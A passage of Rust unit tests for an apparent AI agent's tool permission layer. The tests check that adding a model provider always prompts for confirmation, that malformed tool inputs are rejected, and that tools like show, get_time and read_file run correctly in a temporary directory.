                assert_eq!(perms.decide(name, prep.kind, &prep.subjects, prep.outside, prep.secret), Decision::Allow, "{name}");
            }
        }
        // a provider is always shown first, whatever the mode
        let a = args(json!({"name": "X", "base_url": "https://x.example/v1", "models": ["m"]}));
        let prep = prepare("add_provider", &a, &env).unwrap();
        assert_eq!(prep.kind, ToolKind::Settings);
        assert!(prep.title.contains("プロバイダ「X」を追加する（URL: https://x.example/v1、モデル: m、ツール呼び出し: あり）"));
        for mode in [PermissionMode::Ask, PermissionMode::Yolo, PermissionMode::AutoEdit] {
            let (perms, _) = PermissionState::new(mode, &settings.permissions, roots.clone(), true);
            assert!(matches!(perms.decide("add_provider", prep.kind, &prep.subjects, prep.outside, prep.secret), Decision::Ask(_)));
        }
        // what the app's parser refuses is refused before anything is asked
        assert!(prepare("get_weather", &args(json!({"location": " "})), &env).is_err());
        assert!(prepare("ci_status", &args(json!({"repository": "nope"})), &env).is_err());
        assert!(prepare("show", &args(json!({"html": "a", "port": 3000})), &env).is_err());
        assert!(prepare("add_provider", &args(json!({"name": "X", "base_url": "file:///x", "models": ["m"]})), &env).is_err());
    }

    #[tokio::test]
    async fn run_with_shows_pages_and_adds_providers() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = dir.path().canonicalize().unwrap();
        let roots = vec![cwd.clone()];
        let settings = Settings::default();
        let book = Book::default();
        let client = reqwest::Client::new();
        let cancel = CancellationToken::new();
        let env = env_for(&cwd, &roots, &settings, &book, &client, &cancel);
        let ex = extras(&cwd);
        let ran = run_with("show", &args(json!({"svg": "<svg></svg>", "title": "Logo"})), &env, &ex).await;
        assert!(ran.out.ok);
        let page = ran.page.unwrap();
        assert!(page.path.unwrap().starts_with(cwd.join("session/pages")));
        assert!(ran.provider.is_none());
        let ran = run_with(
            "add_provider",
            &args(json!({"name": "Example", "base_url": "https://api.example.com/v1", "models": ["m1"]})),
            &env,
            &ex,
        )
        .await;
        assert!(ran.out.ok, "{}", ran.out.content);
        let p = ran.provider.unwrap();
        assert_eq!((p.id.as_str(), p.base_url.as_str(), p.models[0].id.as_str()), ("example", "https://api.example.com/v1", "m1"));
        let ran = run_with("get_time", &args(json!({})), &env, &ex).await;
        assert!(ran.out.content.starts_with("Current time: "));
        // the other tools still run as before
        std::fs::write(cwd.join("a.txt"), "hello").unwrap();
        let ran = run_with("read_file", &args(json!({"path": "a.txt"})), &env, &ex).await;
        assert!(ran.out.content.contains("hello"));
    }
}
